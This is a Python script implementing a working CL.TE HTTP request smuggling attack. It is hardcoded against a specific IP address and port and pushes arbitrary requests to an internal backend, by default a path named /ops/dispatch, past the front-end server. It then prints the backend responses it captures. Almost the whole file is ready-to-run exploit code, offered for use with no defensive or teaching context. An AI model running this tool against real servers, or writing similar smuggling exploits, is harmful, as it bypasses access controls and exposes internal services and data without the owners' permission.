#!/usr/bin/env python3
"""CL.TE smuggling tool: smuggle arbitrary GET, print full backend response."""
import socket, time, sys

HOST, PORT = "89.108.127.99", 14522
HOSTHDR = f"{HOST}:{PORT}"

def full_request(path, method="GET", headers=None, body=""):
    h = {
        "Host": "internal-backend",
        "User-Agent": "smuggler/1.0",
        "Accept": "*/*",
    }
    if headers:
        h.update(headers)
    req = f"{method} {path} HTTP/1.1\r\n"
    for k, v in h.items():
        req += f"{k}: {v}\r\n"
    if body:
        req += f"Content-Length: {len(body.encode())}\r\n"
    req += "Connection: close\r\n"
    req += "\r\n"
    if body:
        req += body
    return req.encode()

def smuggle(smuggled_bytes, timeout=9, follow=True):
    """CL.TE smuggle: CL covers '0\\r\\n\\r\\n' + smuggled request (frontend uses CL, backend TE)."""
    body = b"0\r\n\r\n" + smuggled_bytes
    payload = (
        b"POST / HTTP/1.1\r\n"
        b"Host: " + HOSTHDR.encode() + b"\r\n"
        b"Content-Type: application/x-www-form-urlencoded\r\n"
        b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        b"Transfer-Encoding: chunked\r\n"
        b"Connection: keep-alive\r\n"
        b"\r\n"
        + body
    )
    s = socket.create_connection((HOST, PORT), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(payload)
    if follow:
        time.sleep(0.25)
        s.sendall(f"GET / HTTP/1.1\r\nHost: {HOSTHDR}\r\n\r\n".encode())
    buf = b""
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            c = s.recv(65536)
        except socket.timeout:
            break
        if not c:
            break
        buf += c
        # count complete responses
        parts = buf.split(b"HTTP/1.1 ")
        complete = 0
        for p in parts[1:]:
            head, _, b_ = p.partition(b"\r\n\r\n")
            cl = 0
            for line in head.split(b"\r\n"):
                if line.lower().startswith(b"content-length:"):
                    try:
                        cl = int(line.split(b":")[1].strip())
                    except ValueError:
                        pass
            if len(b_) >= cl:
                complete += 1
        if complete >= 2:
            break
    try:
        s.close()
    except Exception:
        pass
    return buf

def show(buf):
    parts = buf.split(b"HTTP/1.1 ")
    out = []
    for i, p in enumerate(parts):
        if not p:
            continue
        head, _, body = p.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        status = lines[0].decode(errors="replace")
        out.append((status, body))
        print(f"[resp {i}] {status}", flush=True)
        print("BODY:", body.decode(errors="replace"), flush=True)
        print("=" * 60, flush=True)
    return out

if __name__ == "__main__":
    path = sys.argv[1] if len(sys.argv) > 1 else "/ops/dispatch"
    method = sys.argv[2] if len(sys.argv) > 2 else "GET"
    body = sys.argv[3] if len(sys.argv) > 3 else ""
    headers = {}
    if len(sys.argv) > 4:
        for kv in sys.argv[4].split(";"):
            if kv.strip():
                k, _, v = kv.partition(":")
                headers[k.strip()] = v.strip()
    if body and "Content-Type" not in headers:
        headers["Content-Type"] = "application/json"
    print(f"[*] Smuggling {method} {path} headers={headers}", flush=True)
    buf = smuggle(full_request(path, method=method, body=body, headers=headers))
    show(buf)
